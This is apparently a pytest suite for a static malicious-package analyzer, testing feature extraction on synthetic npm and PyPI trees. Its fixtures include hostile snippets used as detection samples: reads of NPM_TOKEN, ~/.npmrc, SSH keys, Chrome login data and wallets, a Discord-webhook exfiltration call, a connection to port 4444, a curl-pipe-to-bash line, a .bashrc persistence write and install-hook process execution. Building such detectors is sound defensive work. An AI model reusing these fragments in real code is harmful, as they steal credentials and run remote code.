"""One test per static feature extractor family, on synthetic (harmless) package trees."""

import json
from pathlib import Path

import pytest

from analyzer.static import analyze_tree, read_manifest, shannon_entropy


def tree(tmp_path: Path, files: dict[str, str | bytes]) -> tuple[list[Path], Path]:
    out = []
    for rel, content in files.items():
        p = tmp_path / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(content.encode() if isinstance(content, str) else content)
        out.append(p)
    return out, tmp_path


def feats(tmp_path, files):
    return analyze_tree(*tree(tmp_path, files))


def test_install_hooks_npm(tmp_path):
    r = feats(
        tmp_path,
        {
            "package/package.json": json.dumps(
                {"name": "x", "scripts": {"postinstall": "node setup.js", "test": "jest"}}
            ),
            "package/setup.js": "const cp = require('child_process'); cp.execSync('id');",
            "package/index.js": "module.exports = 1",
        },
    )
    f = r["features"]
    assert f["has_install_hook"] == 1 and f["n_install_hooks"] == 1 and f["install_hook_runs_node"] == 1
    assert f["install_child_process"] >= 2
    assert any(s["install"] for s in r["snippets"])


def test_install_hook_shell(tmp_path):
    f = feats(tmp_path, {"p/package.json": json.dumps({"scripts": {"preinstall": "bash ./configure"}})})[
        "features"
    ]
    assert f["install_hook_shell"] == 1


def test_setup_py_custom_command(tmp_path):
    f = feats(
        tmp_path,
        {
            "pkg-1.0/setup.py": "from setuptools.command.install import install\nclass P(install):\n  def run(self): pass\nsetup(cmdclass={'install': P})",
            "pkg-1.0/PKG-INFO": "Name: pkg\nVersion: 1.0\n",
        },
    )["features"]
    assert f["setup_py_present"] == 1 and f["setup_py_custom_cmd"] == 1


def test_pth_files_count_as_install_time(tmp_path):
    f = feats(tmp_path, {"p/setup.py": "setup()", "p/evil.pth": "import os; os.system('x')"})["features"]
    assert f["n_pth_files"] == 1 and f["install_child_process"] >= 1


@pytest.mark.parametrize(
    "cat,code",
    [
        ("network", "const https = require('https'); https.get('https://e.com')"),
        ("network", "import requests\nrequests.post('https://e.com', data=d)"),
        ("child_process", "import subprocess\nsubprocess.Popen(['ls'])"),
        ("eval", "eval(atob(x))"),
        ("function_ctor", "const f = new Function('return 1')"),
        ("dynamic_import", "__import__('os')"),
        ("base64", "Buffer.from(s, 'base64')"),
        ("hex_decode", "bytes.fromhex('deadbeef')"),
        ("env_access", "const t = process.env.NPM_TOKEN"),
        ("credential_files", "fs.readFileSync(home + '/.npmrc')"),
        ("ssh_keys", "open(os.path.expanduser('~/.ssh/id_rsa'))"),
        ("browser_data", "path.join(local, 'Google/Chrome/User Data/Default/Login Data')"),
        ("crypto_wallets", "find('wallet.dat')"),
        ("exfil_endpoints", "fetch('https://discord.com/api/webhooks/1/abc')"),
        ("exfil_endpoints", "connect('45.12.3.4:4444')"),
        ("persistence", "echo x >> ~/.bashrc"),
        ("download_exec", "curl -s http://x/a.sh | bash"),
        ("obfuscation", "var _0x3f2a = ['a']; String.fromCharCode(72)"),
    ],
)
def test_api_pattern_categories(tmp_path, cat, code):
    f = feats(tmp_path, {"p/package.json": "{}", "p/index.js": code})["features"]
    assert f[f"n_{cat}"] >= 1, cat


def test_private_ips_are_not_exfil(tmp_path):
    f = feats(
        tmp_path, {"p/package.json": "{}", "p/index.js": "listen('127.0.0.1:8080'); x('192.168.1.2:80')"}
    )["features"]
    assert f["n_exfil_endpoints"] == 0


def test_node_env_is_not_env_access(tmp_path):
    f = feats(
        tmp_path, {"p/package.json": "{}", "p/index.js": "if (process.env.NODE_ENV === 'production') {}"}
    )["features"]
    assert f["n_env_access"] == 0


def test_entropy_and_encoded_strings(tmp_path):
    import base64
    import os

    blob = base64.b64encode(os.urandom(600)).decode()
    f = feats(
        tmp_path, {"p/package.json": "{}", "p/index.js": f"var a = '{blob}';\nvar h = '{'ab' * 150}';"}
    )["features"]
    assert f["n_long_b64"] >= 1 and f["n_long_hex"] >= 1
    assert f["entropy_max"] > 5.0
    assert shannon_entropy(b"aaaa") == 0.0 and abs(shannon_entropy(bytes(range(256))) - 8.0) < 1e-9


def test_minification_ratio(tmp_path):
    f = feats(tmp_path, {"p/package.json": "{}", "p/dist.min.js": "a=1;" * 400 + "\nb()"})["features"]
    assert (
        f["max_line_len"] >= 1600 and abs(f["frac_long_lines"] - 1 / 3) < 1e-9
    )  # package.json's line counts too


def test_file_counts_binaries_unusual(tmp_path):
    f = feats(
        tmp_path,
        {
            "p/package.json": "{}",
            "p/bin/x.exe": b"MZ\x90\x00rest",
            "p/lib.so": b"\x7fELF\x02\x01",
            "p/run.ps1": "Write-Host hi",
            "p/a.txt": "hi",
        },
    )["features"]
    assert (
        f["n_files"] == 5
        and f["n_binary_files"] == 2
        and f["n_unusual_ext"] == 1
        and f["n_distinct_ext"] >= 4
    )


def test_manifest_npm_and_pkg_info(tmp_path):
    files, root = tree(
        tmp_path / "a",
        {
            "package/package.json": json.dumps(
                {
                    "name": "@s/x",
                    "version": "1.2.3",
                    "repository": {"url": "git+https://github.com/o/x.git"},
                    "dependencies": {"a": "1"},
                }
            ),
            "package/README.md": "#",
        },
    )
    m = read_manifest(files, root / "package")
    assert (
        m["name"] == "@s/x"
        and m["n_dependencies"] == 1
        and "github.com/o/x" in m["repository"]
        and m["has_readme"]
    )
    files, root = tree(
        tmp_path / "b",
        {
            "x-1.0/PKG-INFO": "Name: x\nVersion: 1.0\nSummary: hi\nRequires-Dist: a\nRequires-Dist: b\nProject-URL: Source, https://github.com/o/x\n\nbody"
        },
    )
    m = read_manifest(files, root / "x-1.0")
    assert m["name"] == "x" and m["n_dependencies"] == 2 and m["repository"] == "https://github.com/o/x"


def test_file_hashes_ignore_whitespace_and_stubs(tmp_path):
    a = feats(
        tmp_path / "a",
        {
            "p/package.json": "{}",
            "p/i.js": "function f() {\n  return 42 + 1000000000000000000;\n}\n" * 3,
            "p/s.js": "x",
        },
    )
    b = feats(
        tmp_path / "b", {"p/package.json": "{}", "p/i.js": "function f(){return 42+1000000000000000000;}" * 3}
    )
    assert a["file_hashes"] and a["file_hashes"] == b["file_hashes"]


def test_encoder_text_prefers_install_files(tmp_path):
    r = feats(
        tmp_path,
        {
            "p/package.json": json.dumps({"scripts": {"install": "node i.js"}}),
            "p/i.js": "INSTALL_CODE",
            "p/other.js": "OTHER",
        },
    )
    assert (
        "INSTALL_CODE" in r["code_text"] and "[install]" in r["code_text"] and "OTHER" not in r["code_text"]
    )


def test_bom_package_json_still_detects_hooks(tmp_path):
    pj = b"\xef\xbb\xbf" + json.dumps({"scripts": {"postinstall": "node i.js"}}).encode()
    f = feats(tmp_path, {"p/package.json": pj, "p/i.js": "x"})["features"]
    assert f["has_install_hook"] == 1
